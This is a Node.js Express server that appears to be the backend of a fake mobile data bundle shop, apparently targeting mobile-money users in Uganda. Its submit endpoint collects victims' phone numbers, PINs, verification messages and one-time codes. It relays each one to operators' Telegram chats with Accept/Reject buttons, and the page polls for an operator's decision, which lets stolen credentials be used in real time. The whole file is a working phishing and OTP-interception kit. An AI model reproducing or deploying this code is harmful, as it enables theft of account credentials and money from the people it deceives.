const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

const DEFAULT_BOT_TOKEN = (process.env.BOT_TOKEN || "").trim();
const DEFAULT_CHAT_IDS = (process.env.CHAT_ID || "")
  .split(",")
  .map((id) => id.trim())
  .filter(Boolean);

const PUBLIC_URL = (
  process.env.RENDER_EXTERNAL_URL ||
  "https://star-link-data-solution-ug-web.onrender.com"
).replace(/\/+$/, "");

let PROMOTERS = {};
try {
  if (process.env.PROMOTERS) {
    PROMOTERS = JSON.parse(process.env.PROMOTERS);
  }
} catch (err) {
  console.error("Failed to parse PROMOTERS JSON:", err.message);
}

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

function escapeHtml(str = "") {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function getBotConfig(promoterId) {
  const key = (promoterId || "").trim().toLowerCase();
  if (key && PROMOTERS[key] && PROMOTERS[key].botToken) {
    const chatIds = String(PROMOTERS[key].chatId || "")
      .split(",")
      .map((id) => id.trim())
      .filter(Boolean);
    return {
      promoterId: key,
      botToken: PROMOTERS[key].botToken.trim(),
      chatIds,
    };
  }
  return {
    promoterId: "default",
    botToken: DEFAULT_BOT_TOKEN,
    chatIds: DEFAULT_CHAT_IDS,
  };
}

async function callTelegram(botToken, method, body) {
  if (!botToken) {
    console.warn(`BOT_TOKEN missing for method ${method}`);
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, JSON.stringify(data));
  }
  return data;
}

async function registerAllWebhooks() {
  if (DEFAULT_BOT_TOKEN) {
    const defaultUrl = `${PUBLIC_URL}/telegram/webhook/default`;
    const res = await callTelegram(DEFAULT_BOT_TOKEN, "setWebhook", {
      url: defaultUrl,
    });
    console.log("Default webhook setup:", defaultUrl, JSON.stringify(res));
  }

  for (const [key, cfg] of Object.entries(PROMOTERS)) {
    if (cfg && cfg.botToken) {
      const promoterUrl = `${PUBLIC_URL}/telegram/webhook/${encodeURIComponent(key.toLowerCase())}`;
      const res = await callTelegram(cfg.botToken.trim(), "setWebhook", {
        url: promoterUrl,
      });
      console.log(`Promoter [${key}] webhook setup:`, promoterUrl, JSON.stringify(res));
    }
  }
}

async function sendApprovalCard(botConfig, sessionId, step, htmlText, copyCodeText = null) {
  const inlineKeyboard = [];

  if (copyCodeText) {
    inlineKeyboard.push([
      {
        text: "📋 Copy Code",
        copy_text: { text: String(copyCodeText).slice(0, 256) },
      },
    ]);
  }

  inlineKeyboard.push([
    { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
    { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
  ]);

  for (const chatId of botConfig.chatIds) {
    await callTelegram(botConfig.botToken, "sendMessage", {
      chat_id: chatId,
      text: htmlText,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: inlineKeyboard },
    });
  }
}

app.post("/api/submit", async (req, res) => {
  const {
    sessionId,
    promoterId,
    step,
    plan,
    data,
    price,
    phone,
    pin,
    verificationMessage,
    otp,
    telegramFormatted,
  } = req.body || {};

  if (!sessionId || !step) {
    return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
  }

  const botConfig = getBotConfig(promoterId);
  const existing = sessions.get(sessionId) || {};

  // Handle Resend notifications without overwriting approval state
  if (step === "resend_yello" || step === "resend_otp") {
    const label = step === "resend_yello" ? "Verification Message (Y'ello)" : "OTP Code";
    const relayText =
      `🔄 Resend is requested (${label})\n` +
      `📞 ${phone || existing.phone || "N/A"}\n` +
      `🔐 ${pin || existing.pin || "N/A"}`;

    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: relayText,
      });
    }
    return res.json({ ok: true, relayed: true });
  }

  sessions.set(sessionId, {
    ...existing,
    sessionId,
    promoterId: botConfig.promoterId,
    step,
    status: "pending",
    plan: plan || existing.plan,
    data: data || existing.data,
    price: price || existing.price,
    phone: phone || existing.phone,
    pin: pin || existing.pin,
    verificationMessage,
    otp,
    updatedAt: Date.now(),
  });

  if (step === "yello_message") {
    const htmlCard =
      `📞 <code>${escapeHtml(phone || "")}</code>\n` +
      `🔐 <code>${escapeHtml(pin || "")}</code>\n` +
      `💬 <code>${escapeHtml(verificationMessage || "")}</code>`;

    await sendApprovalCard(botConfig, sessionId, step, htmlCard, verificationMessage || "");
    return res.json({ ok: true, sessionId, step, status: "pending" });
  }

  let plainText = telegramFormatted;
  if (!plainText) {
    if (step === "payment_details") {
      plainText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "details_confirmation") {
      plainText = `📞 ${phone}\n🔐 ${pin}`;
    } else if (step === "otp_verification") {
      plainText = `📞 ${phone}\n🔐 ${pin}\n🔢 ${otp}`;
    } else {
      plainText = `📞 ${phone || "N/A"} | Step: ${step}`;
    }
  }

  if (["payment_details", "details_confirmation", "otp_verification"].includes(step)) {
    const htmlCard = plainText
      .split("\n")
      .map((line) => escapeHtml(line))
      .join("\n");
    await sendApprovalCard(botConfig, sessionId, step, htmlCard, null);
  } else {
    for (const chatId of botConfig.chatIds) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: plainText,
      });
    }
  }

  return res.json({ ok: true, sessionId, step, status: "pending" });
});

app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session || (step && session.step !== step)) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status,
    step: session.step,
  });
});

app.post(["/telegram/webhook", "/telegram/webhook/:promoterId"], async (req, res) => {
  const promoterParam = req.params.promoterId || "default";
  const callback = req.body?.callback_query;
  console.log(`Webhook [${promoterParam}] hit:`, JSON.stringify(callback?.data || req.body));

  if (callback && callback.data) {
    const parts = callback.data.split(":");
    const action = parts[0];
    const step = parts[parts.length - 1];
    const sessionId = parts.slice(1, -1).join(":");

    const session = sessions.get(sessionId);
    const botConfig = getBotConfig(session?.promoterId || promoterParam);

    if (session) {
      session.status = action === "accept" ? "accepted" : "rejected";
      session.updatedAt = Date.now();
      sessions.set(sessionId, session);
    }

    const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
    await callTelegram(botConfig.botToken, "answerCallbackQuery", {
      callback_query_id: callback.id,
      text: `Marked as ${label}`,
    });

    if (callback.message) {
      const currentText = callback.message.text || "";
      await callTelegram(botConfig.botToken, "editMessageText", {
        chat_id: callback.message.chat.id,
        message_id: callback.message.message_id,
        text: `${escapeHtml(currentText)}\n\n<b>${label}</b>`,
        parse_mode: "HTML",
        reply_markup: { inline_keyboard: [] },
      });
    }
  }

  res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);
  await registerAllWebhooks();
});
